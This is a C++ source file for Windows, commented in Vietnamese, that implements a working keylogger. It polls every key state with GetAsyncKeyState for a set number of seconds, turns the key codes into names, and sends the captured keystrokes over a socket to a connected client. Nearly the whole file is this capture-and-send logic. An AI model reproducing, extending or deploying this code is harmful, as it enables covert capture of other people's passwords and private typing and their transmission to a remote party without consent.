#include "all.h"


std::vector<SOCKET> clients;  // Lưu trữ các client đã kết nối
std::mutex mtx;
std::condition_variable cv_condition_variable;
bool isClientConnected = false;  // Biến cờ báo hiệu khi có client kết nối

// Hàm chuyển mã phím thành tên (*)
std::string keyToString(int key) {
    std::unordered_map<int, std::string> keyMap = {
        {VK_ESCAPE, "ESCAPE"},
        {VK_TAB, "TAB"},
        {VK_SHIFT, "SHIFT"},
        {VK_CONTROL, "CONTROL"},
        {VK_MENU, "ALT"},
        {VK_LEFT, "LEFT-ARROW"},
        {VK_RIGHT, "RIGHT-ARROW"},
        {VK_UP, "UP-ARROW"},
        {VK_DOWN, "DOWN-ARROW"},
        {VK_HOME, "HOME"},
        {VK_END, "END"},
        {VK_PRIOR, "PAGE-UP"},
        {VK_NEXT, "PAGE-DOWN"},
        {VK_F1, "F1"}, {VK_F2, "F2"}, {VK_F3, "F3"},
        {VK_F4, "F4"}, {VK_F5, "F5"}, {VK_F6, "F6"},
        {VK_F7, "F7"}, {VK_F8, "F8"}, {VK_F9, "F9"},
        {VK_F10, "F10"}, {VK_F11, "F11"}, {VK_F12, "F12"},
        {VK_BACK, "BACKSPACE"},
        {VK_SPACE, "SPACE"},
        {VK_RETURN, "ENTER"},
        {VK_LSHIFT, "LEFT-SHIFT"},
        {VK_RSHIFT, "RIGHT-SHIFT"},
        {VK_LCONTROL, "LEFT-CONTROL"},
        {VK_RCONTROL, "RIGHT-CONTROL"},
        {VK_LMENU, "LEFT-ALT"},
        {VK_RMENU, "RIGHT-ALT"},
        {VK_CAPITAL, "CAPS-LOCK"},
        {VK_NUMLOCK, "NUM-LOCK"},
        {VK_SCROLL, "SCROLL-LOCK"},
        {VK_INSERT, "INSERT"},
        {VK_DELETE, "DELETE"},
        {VK_PAUSE, "PAUSE"},
        {VK_LWIN, "LEFT-WINDOWS"},
        {VK_RWIN, "RIGHT-WINDOWS"},
        {VK_APPS, "APPLICATIONS"},
        {VK_OEM_1, "OEM-1"},
        {VK_OEM_2, "OEM-2"},
        {VK_OEM_3, "OEM-3"},
        {VK_OEM_4, "OEM-4"},
        {VK_OEM_5, "OEM-5"},
        {VK_OEM_6, "OEM-6"},
        {VK_OEM_7, "OEM-7"},
        {VK_OEM_8, "OEM-8"},
        {VK_OEM_PLUS, "OEM-PLUS"},
        {VK_OEM_COMMA, "OEM-COMMA"},
        {VK_OEM_MINUS, "OEM-MINUS"},
        {VK_OEM_PERIOD, "OEM-PERIOD"},
        {VK_OEM_102, "OEM-102"},
        {VK_PROCESSKEY, "PROCESS-KEY"},
        {VK_PACKET, "PACKET"}
    };

    if (keyMap.find(key) != keyMap.end()) {
        return keyMap[key];
    }

    if (key >= 8 && key <= 255) {
        return std::string(1, static_cast<char>(key));  // Convert key code to ASCII char
    }

    return "[UNKNOWN]";  // If unrecognized key
}



// Hàm xử lý các phím nhấn từ server và gửi đến các client (*)
void keyPressHandler(int clientSocket, int timeToDo) {
    std::string pressedKeys = "";
    auto startTime = std::chrono::steady_clock::now();

    // Lắng nghe phím trong vòng 30 giây sau khi có client kết nối
    //{
    //    std::unique_lock<std::mutex> lock(mtx);
    //    cv.wait(lock, [] { return isClientConnected; });  // Đợi cho đến khi có client kết nối
    //}

    std::cout << "Keylogger start: " << std::endl;

    // Bộ nhớ tạm để theo dõi trạng thái của các phím
    std::unordered_map<int, bool> keyState;

    // Lắng nghe phím trong vòng ... giây
    while (std::chrono::steady_clock::now() - startTime < std::chrono::seconds(timeToDo)) {
        for (int key = 8; key <= 255; key++) {
            bool isKeyPressed = (GetAsyncKeyState(key) & 0x8000) != 0;

            if (isKeyPressed && keyState[key] == false && key != VK_SHIFT && key != VK_CONTROL && key != VK_MENU) {  // Chỉ gửi khi phím mới được nhấn
                pressedKeys += keyToString(key) + " ";
                std::cout << "Key pressed: " << keyToString(key) << std::endl;
            }

            // Cập nhật trạng thái phím
            keyState[key] = isKeyPressed;
        }

        std::this_thread::sleep_for(std::chrono::milliseconds(50));  // Reduce CPU usage
    }

    // Sau ... giây, gửi các phím đã nhấn đến các client

    if (pressedKeys.empty()) {
        // Nếu không có phím nào được nhấn, gửi "0"
        pressedKeys = "0";
    }

    int sendResult = send(clientSocket, pressedKeys.c_str(), pressedKeys.size(), 0);
    if (sendResult == SOCKET_ERROR) { // SOCKET_ERROR thường là -1 trên Linux hoặc Windows
        std::cerr << "Error sending data: " << WSAGetLastError() << std::endl; // Trên Windows, dùng WSAGetLastError()
    }
    else {
        std::cout << "Data sent successfully: " << pressedKeys << std::endl;
    }
}